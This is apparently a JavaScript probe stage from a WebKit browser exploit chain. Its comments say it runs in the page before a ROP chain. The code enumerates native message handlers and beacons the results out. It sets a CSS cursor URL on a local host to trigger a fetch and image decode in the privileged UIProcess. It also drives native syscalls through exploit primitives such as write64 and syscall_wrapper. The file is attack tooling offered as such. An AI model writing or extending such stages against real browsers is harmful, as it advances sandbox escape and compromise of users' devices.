// probe445 — page-level recon of the WebContent->UIProcess bridge.
// The browser audit found a live authenticated WebKit socketpair and ranked
// the native bridge / SetCursor image path as the UIProcess surfaces. This
// probe runs in the page realm before the ROP chain:
//   - list window.webkit.messageHandlers (native bridge reachability),
//   - set a CSS cursor URL to the host (SetCursor 0xf8: page fetch + image
//     decode in the UIProcess; host.log proves the fetch),
//   - report document/window availability.
const SYS = { nanosleep: 240 };
let ts = 0;
function poc_prepare() {
  ts = malloc(16); write64(ts, 3n); write64(ts + 8, 0n);
  try {
    const w = (typeof window !== 'undefined') ? window : null;
    const d = (typeof document !== 'undefined') ? document : null;
    const wk = w && w.webkit ? w.webkit : null;
    const mh = wk && wk.messageHandlers ? wk.messageHandlers : null;
    let names = [];
    try { names = mh ? Object.keys(mh) : []; } catch (e) {}
    beacon('P445H', `win=${w ? 1 : 0}|doc=${d ? 1 : 0}|webkit=${wk ? 1 : 0}|mh=${names.join(',')}`);
    if (d && d.body) d.body.style.cursor = 'url(http://192.168.1.10/cur445.png), auto';
  } catch (e) { beacon('P445H', 'err'); }
  globalThis.POC_ROUNDS = 2;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [ts, 0], tag: 'wait' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) return false;
  beacon('P445', `done=1`);
  return false;
}
function poc_finish() {}
